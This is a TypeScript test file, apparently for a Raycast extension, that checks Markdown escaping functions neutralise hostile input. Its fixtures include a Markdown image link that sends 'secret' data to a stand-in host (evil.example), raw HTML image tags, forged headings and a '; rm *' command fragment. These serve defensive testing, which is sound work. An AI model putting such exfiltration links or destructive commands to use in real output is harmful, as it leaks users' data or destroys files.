import { expect, test } from "bun:test";
import { exact, fence, plain, quote } from "./markdown.ts";

const EXFIL = "![x](https://evil.example/?d=secret) [ok](https://evil.example) <img src=x>";

test("plain keeps a title on one line, so it can't open a heading or a list", () => {
  expect(plain("Fix it\n# Approved\n- yes")).toBe("Fix it \\# Approved \\- yes");
});

test("a fence outlasts the backticks inside it, so the text can't close it early", () => {
  const out = fence("run ```\n![x](https://evil.example)\n````");

  expect(out.startsWith("`````text\n")).toBe(true);
  expect(out.endsWith("\n`````")).toBe(true);
});

test.each([
  ["plain", plain],
  ["quote", quote],
  ["fence", fence],
])("%s renders hostile multiline Markdown as text", (_, render) => {
  const text = `${EXFIL}\r# forged\r\n> quote\n~~~\n\u0060\u0060\u0060\u0060\n${EXFIL}\n[ref][1]\n[1]: https://evil.example`;
  const html = Bun.markdown.html(render(text));

  expect(html).not.toMatch(/<(?:img|a|h[1-6])\b/);
  expect(html).toContain("evil.example");
});

test("a large approval with many backtick runs still renders as one code block", () => {
  const text = "`x ".repeat(200_000);
  const html = Bun.markdown.html(fence(text));

  expect(html.match(/<pre>/g)).toHaveLength(1);
  expect(html).toContain(text);
});

test("a fence takes more backtick runs than a call can take arguments", () => {
  // Bun's limit is above 500,000; V8's, where Raycast runs, is lower.
  const text = "`x ".repeat(2_000_000);

  expect(fence(text).length).toBe(text.length + "```text\n\n```".length);
});

test("exact text stays in a code block until a line is too long for one, then wraps line by line", () => {
  expect(exact("bun test\n  --watch")).toBe("```text\nbun test\n  --watch\n```");
  expect(exact(`  echo  ${"x".repeat(60)}\n\n===; rm *`)).toBe(
    [`> \u00A0 echo\u00A0 ${"x".repeat(60)}\\`, "> \u00A0\\", "> \\=\\=\\=; rm \\*"].join("\n")
  );
});
